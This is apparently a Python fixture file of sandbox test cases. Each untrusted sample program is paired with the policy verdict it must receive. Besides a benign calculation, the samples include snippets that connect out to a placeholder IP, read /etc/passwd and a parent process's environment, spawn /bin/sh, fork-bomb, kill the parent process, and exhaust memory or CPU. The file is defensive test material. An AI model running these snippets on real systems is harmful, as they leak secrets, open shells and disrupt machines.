"""Untrusted programs for the sandbox, each with the verdict the policy must produce."""

SAMPLES = {
    "benign": ("An ordinary calculation", "ok", "print(sum(i * i for i in range(1000)))"),
    "exfiltrate": ("Send data out over the network", "denied by kernel policy",
                   "import socket\ns = socket.socket()\ns.connect(('203.0.113.9', 443))\nprint('sent')"),
    "steal-secret": ("Read the platform's secret file", "denied by kernel policy",
                     "print(open('/etc/passwd').read())"),
    "parent-env": ("Read another process's environment", "denied by kernel policy",
                   "import os\nprint(open(f'/proc/{os.getppid()}/environ').read())"),
    "shell": ("Start a shell", "denied by kernel policy",
              "import subprocess\nprint(subprocess.run(['/bin/sh', '-c', 'id']))"),
    "fork-bomb": ("Fork bomb", "denied by kernel policy", "import os\nwhile True:\n    os.fork()"),
    "kill-neighbour": ("Kill the process that runs it", "denied by kernel policy",
                       "import os\nos.kill(os.getppid(), 9)\nprint('killed it')"),
    "memory": ("Eat all the memory", "stopped: memory limit", "x = bytearray(2 * 1024 ** 3)"),
    "spin": ("Loop forever", "killed: cpu limit", "while True:\n    pass"),
}
NEEDS_LANDLOCK = {"steal-secret", "parent-env"}
